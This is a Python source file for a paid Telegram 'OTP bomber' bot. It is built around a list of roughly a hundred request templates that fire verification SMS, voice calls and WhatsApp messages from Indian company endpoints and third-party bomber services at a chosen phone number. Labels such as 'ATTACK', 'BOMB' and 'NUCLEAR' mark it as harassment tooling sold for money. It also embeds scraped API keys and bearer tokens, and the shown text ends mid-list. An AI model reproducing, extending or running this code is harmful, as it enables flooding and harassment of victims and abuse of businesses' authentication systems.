import asyncio
import aiohttp
import io
import json
import logging
import os
import random
import sqlite3
import time
from datetime import datetime, timedelta
from dotenv import load_dotenv
from telegram import (
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardMarkup,
    KeyboardButton,
)
from telegram.ext import (
    Application,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
    CallbackQueryHandler,
)

import hosting

load_dotenv()

# ==========================================
# ⚙️ CONFIGURATION & CREDENTIALS
# ==========================================
BOT_TOKEN = os.getenv("BOT_TOKEN")
ADMIN_ID = int(os.getenv("ADMIN_ID"))
DB_NAME = os.getenv("DB_NAME", "stallion_premium.db")
MAX_CONCURRENT_REQUESTS = int(os.getenv("MAX_CONCURRENT_REQUESTS", "50"))

NORMAL_DURATION = 2
PREMIUM_DURATION = 60
REFERRAL_REWARD_HOURS = 1
NORMAL_API_POWER_RATIO = 0.5

COIN_COST_PER_MINUTE = 5
DAILY_GIFT_COINS = 20

ADMIN_CONTACT = "@STALLIONAdminBot"

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

# ==========================================
# 📦 PURCHASE CATALOG
# ==========================================
PURCHASE_CATALOG = {
    "pkg_10":  {"name": "🔥 10 Days Storm",          "default_price": "₹99",   "days": 10},
    "pkg_30":  {"name": "⚡ 30 Days Nuclear",         "default_price": "₹299",  "days": 30},
    "pkg_365": {"name": "☢️ 365 Days Atomic",         "default_price": "₹1200",  "days": 365},
    "src":     {"name": "💻 Buy This Bot Source Code", "default_price": "₹2000", "days": 0},
}

PREMIUM_PACKAGES = {
    "10":  {"days": 10,  "price": "₹99",  "name": "🔥 10 Days Storm"},
    "30":  {"days": 30,  "price": "₹299", "name": "⚡ 30 Days Nuclear"},
    "365": {"days": 365, "price": "₹1200", "name": "☢️ 365 Days Atomic"},
}

# ==========================================
# 🚀 API POOL
# ==========================================
ALL_APIS =  [   {"name": "🔥Swiggy Call", "url": lambda p, d: f"https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST",
     "headers": {"Content-Type": "application/json", "Origin": "https://www.swiggy.com", "Referer": "https://www.swiggy.com/"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "🔥MagicPin Call", "url": lambda p, d: f"https://webapi.magicpin.in/ultron-web/sentAuthOtp_v2/", "method": "POST",
     "headers": {"Content-Type": "application/json", "auth-secret-key": "kQLMCQBrfevxhzuPpFWT", "origin": "https://magicpin.in"}, "body": lambda p, d: f'{{"phoneNumber":"91{p}","authMethod":"call","token":""}}'},
    {"name": "🔥Refyne IVR", "url": lambda p, d: f"https://prod-api.refyne.co.in/auth/v3/send-otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"channel":"IVR","recipient":"{p}"}}'},
    {"name": "🔥Zomato Call", "url": lambda p, d: f"https://www.zomato.com/php/asyncLogin.php", "method": "POST",
     "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": lambda p, d: f"phone={p}"},
    {"name": "🔥TataCapital Voice", "url": lambda p, d: f"https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","isOtpViaCallAtLogin":"true"}}'},
    {"name": "🔥1MG Call", "url": lambda p, d: f"https://www.1mg.com/auth_api/v6/create_token", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"number":"{p}","otp_on_call":true}}'},
    {"name": "🔥Flipkart Call", "url": lambda p, d: f"https://2.rome.api.flipkart.com/api/4/user/otp/generate", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobileNumber":"{p}"}}'},
    {"name": "🔥SonyLiv Voice", "url": lambda p, d: f"https://apiv2.sonyliv.com/AGL/2.8/A/ENG/MWEB/IN/UP/CREATEOTP-V2", "method": "POST",
     "headers": {"Content-Type": "application/json", "app_version": "3.8.3"}, "body": lambda p, d: f'{{"mobileNumber":"{p}","smsType":"Voice","channelPartnerID":"MSMIND","country":"IN","otpSize":4,"isMobileMandatory":true,"loginType":"REGISTERORSIGNIN"}}'},
    {"name": "🔥Snitch Voice", "url": lambda p, d: f"https://www.snitch.com/api/auth/resend-otp?mode=voice", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile_number":"+91{p}"}}'},
    {"name": "🔥Ixigo Call", "url": lambda p, d: f"https://www.ixigo.com/api/v4/oauth/dual/mobile/send-otp", "method": "POST",
     "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": lambda p, d: f"token=0732ff21f3263cee48320831c049192e22ffa805b4ca14add9c963945e4de6dde05739779f718e1fe35faa7297ac035389752adfda0548baf249b0d9fdc6a05f&sixDigitOTP=true&prefix=%2B91&phone={p}&resendOnCall=true"},
    {"name": "🔥MakeMyTrip Call", "url": lambda p, d: f"https://www.makemytrip.com/api/umbrella/otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "🔥Rapido Call", "url": lambda p, d: f"https://rapido.bike/api/v2/otp/generate", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "🔥Meesho Call", "url": lambda p, d: f"https://api.meesho.com/v2/auth/send_otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}"}}'},
    {"name": "🔥OYO Call", "url": lambda p, d: f"https://api.oyoroomscrm.com/api/v2/user/send_otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}"}}'},
    {"name": "🔥Astroyogi Call", "url": lambda p, d: f"https://comm.astroyogi.com/api/OtpComm/SendOtp", "method": "POST",
     "headers": {"Content-Type": "application/json", "Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJVc2VyVHlwZSI6IldlYlVzZXIiLCJFbnRpdHlJZCI6IjAiLCJTb3VyY2VVc2VyVHlwZSI6IiIsIlNvdXJjZUVudGl0eUlkIjoiIiwibmJmIjoxNzgwMTY4NDY1LCJleHAiOjE3ODc5NDQ0NjV9."},
     "body": lambda p, d: f'{{"phoneCode":"91","countryCode":"IN","mobileNumber":"{p}","platform":"Web","requestType":"call","countryCodeByHeader":"IN"}}'},
    {"name": "💬KPN Fresh WA", "url": lambda p, d: f"https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone_number":{{"number":"{p}","country_code":"+91"}}}}'},
    {"name": "💬Refyne WA", "url": lambda p, d: f"https://prod-api.refyne.co.in/auth/v3/send-otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"channel":"WHATSAPP","recipient":"{p}"}}'},
    {"name": "💬HERE WA", "url": lambda p, d: f"https://app-api.here.co.in/users/v1/customer-portal/send-otp-for-portal", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","countryCodeId":"b43569eb-6798-43fb-8d27-47d55d7c544b","source":"whatsapp"}}'},
    {"name": "💬VisitApp WA", "url": lambda p, d: f"https://api.getvisitapp.com/v3/new-auth/login-phone", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"channel":"whatsapp","resend":true,"countryCode":91,"phone":"{p}","platform":"WEB"}}'},
    {"name": "💬EkaCare WA", "url": lambda p, d: f"https://auth.eka.care/auth/init", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"payload":{{"allowWhatsapp":true,"mobile":"+91{p}"}},"type":"mobile"}}'},
    {"name": "💬MamaEarth WA", "url": lambda p, d: f"https://auth.mamaearth.in/v1/auth/initiate-signup", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "💬Havells WA", "url": lambda p, d: f"https://havells.com/otplogin/account/otploginpost/", "method": "POST",
     "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": lambda p, d: f"form_key=GvFYqgGVWCkuLoNT&mobile_number={p}&is_whatsapp_promo=on"},
    {"name": "💬HeroFinCorp WA", "url": lambda p, d: f"https://loans.apps.herofincorp.com/api/generateOtp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","terms":true,"whatsapp":true}}'},
    {"name": "💬MakeMyTrip WA", "url": lambda p, d: f"https://mapi.makemytrip.com/ext/web/pwa/send/token/SIGNUP_OTP?region=in&language=eng&currency=inr", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"loginId":"{p}","type":6,"isEncoded":false,"channel":["MOBILE","WHATSAPP"],"appHashKey":"@www.makemytrip.com #","countryCode":"91"}}'},
    {"name": "💬RegistaniaChar WA", "url": lambda p, d: f"https://admin.registaniachar.com/api/whatsapp/send-otp", "method": "POST",
     "headers": {"Content-Type": "application/json", "X-Signature": "6d31a2232ee5ec6e868d2eade30e657ddce8f6ff4b417818313feef6a220a553"}, "body": lambda p, d: f'{{"phone":"{p}"}}'},
    {"name": "📱NoBroker", "url": lambda p, d: f"https://www.nobroker.in/api/v3/account/otp/send", "method": "POST",
     "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": lambda p, d: f"phone={p}&countryCode=IN"},
    {"name": "📱Revv", "url": lambda p, d: f"https://st-core-admin.revv.co.in/stCore/api/customer/v1/init", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","deviceType":"website"}}'},
    {"name": "📱Apna", "url": lambda p, d: f"https://production.apna.co/api/userprofile/v1/otp/", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"hash_type":"original","phone_number":"91{p}","retries":0}}'},
    {"name": "📱CreditSea", "url": lambda p, d: f"https://backend.creditsea.com/api/v1/otp/generate-otp", "method": "POST",
     "headers": {"Content-Type": "application/json", "platform": "CREDITSEA"}, "body": lambda p, d: f'{{"phoneNumber":"{p}","isWebUser":true}}'},
    {"name": "📱Udaan", "url": lambda p, d: f"https://auth.udaan.com/api/otp/send?client_id=udaan-v2&whatsappConsent=true", "method": "POST",
     "headers": {"Content-Type": "application/x-www-form-urlencoded", "x-app-id": "udaan-auth"}, "body": lambda p, d: f"mobile={p}"},
    {"name": "📱IGP", "url": lambda p, d: f"https://www.igp.com/v2/loginSignup", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"email":"","mprefix":"91","mob":"{p}","cid":"99","claimNumber":false,"newUserFlag":false,"verifyOtp":false,"otp":"","isGuest":false,"isInternational":false}}'},
    {"name": "📱JioSaavn", "url": lambda p, d: f"https://api1.jiosaavn.com/jio/sendOtp?__call=jio%2FsendOtp&api_version=4&_format=json&_marker=0&ctx=wap6dot0", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone_number":"+91{p}"}}'},
    {"name": "📱Licious", "url": lambda p, d: f"https://www.licious.com/auth/api/v1/sendOtp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","countryCode":"+91"}}'},
    {"name": "📱Zepto", "url": lambda p, d: f"https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobileNumber":"{p}"}}'},
    {"name": "📱Lenskart", "url": lambda p, d: f"https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phoneCode":"+91","telephone":"{p}"}}'},
    {"name": "📱PharmEasy", "url": lambda p, d: f"https://pharmeasy.in/api/v2/auth/send-otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}"}}'},
    {"name": "📱Wakefit", "url": lambda p, d: f"https://api.wakefit.co/api/consumer-sms-otp/", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "📱ShipRocket", "url": lambda p, d: f"https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobileNumber":"{p}"}}'},
    {"name": "📱RentoMojo", "url": lambda p, d: f"https://www.rentomojo.com/api/RMUsers/isNumberRegistered", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}"}}'},
    {"name": "📱Khatabook", "url": lambda p, d: f"https://api.khatabook.com/v1/auth/request-otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","app_signature":"wk+avHrHZf2"}}'},
    {"name": "📱RummyCircle", "url": lambda p, d: f"https://www.rummycircle.com/api/fl/auth/v3/getOtp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","isPlaycircle":false}}'},
    {"name": "📱PayMeIndia", "url": lambda p, d: f"https://api.paymeindia.in/api/v2/authentication/phone_no_verify/", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","app_signature":"S10ePIIrbH3"}}'},
    {"name": "📱PaisaOnSalary", "url": lambda p, d: f"https://cms.paisaonsalary.com/api/Api/Website/InstantJourneyController/appCustomerRegisteration", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","event_name":"login"}}'},
    {"name": "📱LoanZap", "url": lambda p, d: f"https://webapi.loanzap.in/v2/apply-loan/register-user", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"name":"Binod","mobile":"{p}","email":"test@gmail.com","terms":"1"}}'},
    {"name": "📱Moglix", "url": lambda p, d: f"https://apinew.moglix.com/nodeApi/v1/login/sendOtpV2", "method": "POST",
     "headers": {"Content-Type": "application/json", "x-platform": "PWA"}, "body": lambda p, d: f'{{"email":"","phone":"{p}","type":"p","source":"signup","buildVersion":"37.3.1","metaSource":"","device":"mobile"}}'},
    {"name": "📱PhysicsWallah", "url": lambda p, d: f"https://api.penpencil.co/v1/users/register/5eb393ee95fab7468a79d189?smsType=0", "method": "POST",
     "headers": {"Content-Type": "application/json", "client-type": "WEB", "client-id": "5eb393ee95fab7468a79d189"}, "body": lambda p, d: f'{{"mobile":"{p}","countryCode":"+91","subOrgId":"SUB-PWLI000"}}'},
    {"name": "📱BajajFinserv", "url": lambda p, d: f"https://apigateway.bajajfinserv.in/apigateway/otp/sso", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobileNumber":"{p}","source":"WEB"}}'},
    {"name": "📱SmartCoin", "url": lambda p, d: f"https://webapp.smartcoin.co.in/webflow/pre_auth/otp/request", "method": "POST",
     "headers": {"Content-Type": "application/json", "user_platform": "WEBFLOW", "platform_code": "olyv"}, "body": lambda p, d: f'{{"phone_number":"{p}","app_version":"100101","channel":"SMS","request_type":"REGISTRATION","onboarding_consent":true}}'},
    {"name": "📱OLX", "url": lambda p, d: f"https://www.olx.in/api/auth/authenticate?lang=en-IN", "method": "POST",
     "headers": {"Content-Type": "application/json", "user-agent": "okhttp/3.9.1"}, "body": lambda p, d: f'{{"method":"sms","phone":"{p}","language":"en-IN","grantType":"retry"}}'},
    {"name": "📱Sephora", "url": lambda p, d: f"https://sephora.in/api/service/application/user/authentication/v1.0/login/otp?platform=6523fa5f41f4eb4c10a1d869", "method": "POST",
     "headers": {"Content-Type": "application/json", "authorization": "Bearer NjUyM2ZhNWY0MWY0ZWI0YzEwYTFkODY5Ong5Z0hpYWVpZA=="}, "body": lambda p, d: f'{{"mobile":"{p}","country_code":"91"}}'},
    {"name": "📱Droom", "url": lambda p, d: f"https://api.droom.in/v1/user/send-otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","country_code":"91"}}'},
    {"name": "📱Puma", "url": lambda p, d: f"https://in.puma.com/on/demandware.store/Sites-IN-Site/en_IN/Login-OtpRegistration", "method": "POST",
     "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": lambda p, d: f"dwfrm_phone={p}&format=ajax"},
    {"name": "📱Decathlon", "url": lambda p, d: f"https://www.decathlon.in/api/v1/auth/sendOTP", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","isLogin":true}}'},
    {"name": "📱Groww", "url": lambda p, d: f"https://groww.in/api/v2/auth/otp/send", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","platform":"WEB"}}'},
    {"name": "📱RedBus", "url": lambda p, d: f"https://www.redbus.in/api/v2/auth/otp/send", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","source":"web"}}'},
    {"name": "📱Dominos", "url": lambda p, d: f"https://pizzaonline.dominos.co.in/api/v2/customer/sendOtp", "method": "POST",
     "headers": {"Content-Type": "application/json", "Origin": "https://pizzaonline.dominos.co.in"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "📱BigBasket", "url": lambda p, d: f"https://www.bigbasket.com/bb-oauth/api/v2.0/otp/generate/", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile_number":"{p}"}}'},
    {"name": "📱Blinkit", "url": lambda p, d: f"https://api.grofers.com/v5/otp", "method": "POST",
     "headers": {"Content-Type": "application/json", "Origin": "https://blinkit.com"}, "body": lambda p, d: f'{{"phone":"{p}"}}'},
    {"name": "📱Hungama", "url": lambda p, d: f"https://communication.api.hungama.com/v1/communication/otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobileNo":"{p}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}}'},
    {"name": "📱Doubtnut", "url": lambda p, d: f"https://api.doubtnut.com/v4/student/login", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone_number":"{p}","language":"en"}}'},
    {"name": "📱Snitch", "url": lambda p, d: f"https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile_number":"+91{p}"}}'},
    {"name": "📱BeepKart", "url": lambda p, d: f"https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","city":362}}'},
    {"name": "📱Otpless", "url": lambda p, d: f"https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","selectedCountryCode":"+91"}}'},
    {"name": "📱MyHubble", "url": lambda p, d: f"https://api.myhubble.money/v1/auth/otp/generate", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phoneNumber":"{p}","channel":"SMS"}}'},
    {"name": "📱TataCapital Biz", "url": lambda p, d: f"https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobileNumber":"{p}","deviceOs":"Android","sourceName":"MitayeFaasleWebsite"}}'},
    {"name": "📱DealShare", "url": lambda p, d: f"https://services.dealshare.in/userservice/api/v1/user-login/send-login-code", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","hashCode":"k387IsBaTmn"}}'},
    {"name": "📱Snapmint", "url": lambda p, d: f"https://api.snapmint.com/v1/public/sign_up", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}"}}'},
    {"name": "📱Housing.com", "url": lambda p, d: f"https://login.housing.com/api/v2/send-otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","country_url_name":"in"}}'},
    {"name": "📱Netmeds", "url": lambda p, d: f"https://apiv2.netmeds.com/mst/rest/v1/id/details/", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "📱Nykaa", "url": lambda p, d: f"https://www.nykaa.com/app-api/index.php/customer/send_otp", "method": "POST",
     "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": lambda p, d: f"source=sms&app_version=3.0.9&mobile_number={p}&platform=ANDROID&domain=nykaa"},
    {"name": "📱Animall", "url": lambda p, d: f"https://animall.in/zap/auth/login", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","signupPlatform":"NATIVE_ANDROID"}}'},
    {"name": "📱Entri", "url": lambda p, d: f"https://entri.app/api/v3/users/check-phone/", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}"}}'},
    {"name": "📱Cosmofeed", "url": lambda p, d: f"https://prod.api.cosmofeed.com/api/user/authenticate", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","version":"1.4.28"}}'},
    {"name": "📱Aakash", "url": lambda p, d: f"https://antheapi.aakash.ac.in/api/generate-lead-otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile_number":"{p}","activity_type":"aakash-myadmission"}}'},
    {"name": "📱DeHaat", "url": lambda p, d: f"https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","client_id":"kisan-app"}}'},
    {"name": "📱A23Games", "url": lambda p, d: f"https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","device_id":"android123","model":"Google,Android SDK built for x86,10"}}'},
    {"name": "📱Spencers", "url": lambda p, d: f"https://jiffy.spencers.in/user/auth/otp/send", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "📱ShoppersStop", "url": lambda p, d: f"https://www.shoppersstop.com/services/v2_1/ssl/sendOTP/OB", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","type":"SIGNIN_WITH_MOBILE"}}'},
    {"name": "📱LifestyleStores", "url": lambda p, d: f"https://www.lifestylestores.com/in/en/mobilelogin/sendOTP", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"signInMobile":"{p}","channel":"sms"}}'},
    {"name": "📱PokerBaazi", "url": lambda p, d: f"https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","mfa_channels":"phno"}}'},
    {"name": "📱My11Circle", "url": lambda p, d: f"https://www.my11circle.com/api/fl/auth/v3/getOtp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "📱HealthMug", "url": lambda p, d: f"https://api.healthmug.com/account/createotp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "📱Vyapar", "url": lambda p, d: f"https://vyaparapp.in/api/ftu/v3/send/otp?country_code=91&mobile={p}", "method": "GET"},
    {"name": "📱Kredily", "url": lambda p, d: f"https://app.kredily.com/ws/v1/accounts/send-otp/", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "📱TataMotors", "url": lambda p, d: f"https://cars.tatamotors.com/content/tml/pv/in/en/account/login.signUpMobile.json", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","sendOtp":"true"}}'},
    {"name": "📱MyGov", "url": lambda p, d: f"https://auth.mygov.in/regapi/register_api_ver1/?api_key=57076294a5e2ab7fe000000112c9e964291444e07dc276e0bca2e54b&name=raj&email=&gateway=91&mobile={p}&gender=male", "method": "GET"},
    {"name": "📱TrulyMadly", "url": lambda p, d: f"https://app.trulymadly.com/api/auth/mobile/v1/send-otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","locale":"IN"}}'},
    {"name": "📱CodFirm", "url": lambda p, d: f"https://api.codfirm.in/api/customers/login/otp?medium=sms&phoneNumber=%2B91{p}&email=&storeUrl=bellavita1.myshopify.com", "method": "GET"},
    {"name": "📱Swipe", "url": lambda p, d: f"https://app.getswipe.in/api/user/mobile_login", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","resend":true}}'},
    {"name": "📱MoreRetail", "url": lambda p, d: f"https://omni-api.moreretail.in/api/v1/login/", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","hash_key":"XfsoCeXADQA"}}'},
    {"name": "📱CountryDelight", "url": lambda p, d: f"https://api.countrydelight.in/api/v1/customer/requestOtp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}","platform":"Android","mode":"new_user"}}'},
    {"name": "📱AstroSage", "url": lambda p, d: f"https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={p}", "method": "GET"},
    {"name": "📱Rapido SMS", "url": lambda p, d: f"https://customer.rapido.bike/api/otp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "📱ConfirmTkt", "url": lambda p, d: f"https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={p}", "method": "GET"},
    {"name": "📱Mpokket", "url": lambda p, d: f"https://web-api.mpokket.in/registration/sendOtp", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "📱GoKwik", "url": lambda p, d: f"https://gkx.gokwik.co/v3/gkstrict/auth/otp/send", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"phone":"{p}","country":"in"}}'},
    {"name": "📱CaratLane", "url": lambda p, d: f"https://www.caratlane.com/cg/dhevudu", "method": "POST",
     "headers": {"Content-Type": "application/json"}, "body": lambda p, d: f'{{"query":"mutation {{SendOtp(input: {{mobile: \\"{p}\\",isdCode: \\"91\\",otpType: \\"registerOtp\\"}}) {{status {{message code}}}}}}"}}'},
    {"name": "🌐BombCyber Worker", "url": lambda p, d: f"https://thakur-bombcyber.kundanjha7782.workers.dev/?mobile={p}&count={d}", "method": "GET"},
    {"name": "🌐OTPBomber Vercel", "url": lambda p, d: f"https://otp-bomber-api.vercel.app/api?phone={p}&count={d}", "method": "GET"},
    {"name": "🌐CallSable API", "url": lambda p, d: f"https://call-api-sable.vercel.app/bomb/{p}", "method": "GET"},
         {"name": "🔥 FreeFire Bomber", "url": lambda p, d: f"https://freefire-api.ct.ws/bomber4.php?phone={p}&duration={d}", "method": "GET"},
    {"name": "📞 Call Bomber API", "url": lambda p, d: f"https://call-bomber-50k3t8a6r-rohit-harshes-projects.vercel.app/bomb?number={p}", "method": "GET"},
    {"name": "💥 Bomberr API", "url": lambda p, d: f"https://bomberr.onrender.com/num={p}", "method": "GET"},
    {"name": "👓 Lenskart BLAST", "url": lambda p, d: "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST", "data": lambda p, d: f'{{"phoneCode":"+91","telephone":"{p}"}}'},
    {"name": "🎵 Hungama ATTACK", "url": lambda p, d: "https://communication.api.hungama.com/v1/communication/otp", "method": "POST", "data": lambda p, d: f'{{"mobileNo":"{p}","countryCode":"+91","appCode":"un"}}'},
    {"name": "🚕 Meru Cab STRIKE", "url": lambda p, d: "https://merucabapp.com/api/otp/generate", "method": "POST", "data": lambda p, d: f"mobile_number={p}"},
    {"name": "🏢 NoBroker BOMB", "url": lambda p, d: "https://www.nobroker.in/api/v3/account/otp/send", "method": "POST", "data": lambda p, d: f"phone={p}&countryCode=IN"},
    {"name": "🚢 ShipRocket MISSILE", "url": lambda p, d: "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "method": "POST", "data": lambda p, d: f'{{"mobileNumber":"{p}"}}'},
    {"name": "📝 PenPencil STORM", "url": lambda p, d: "https://api.penpencil.co/v1/users/resend-otp?smsType=1", "method": "POST", "data": lambda p, d: f'{{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{p}"}}'},
    {"name": "💊 1mg NUCLEAR", "url": lambda p, d: "https://www.1mg.com/auth_api/v6/create_token", "method": "POST", "data": lambda p, d: f'{{"number":"{p}","otp_on_call":true}}'},
    {"name": "🛒 KPN Fresh FIRE", "url": lambda p, d: "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB", "method": "POST", "data": lambda p, d: f'{{"phone_number":{{"number":"{p}","country_code":"+91"}}}}'},
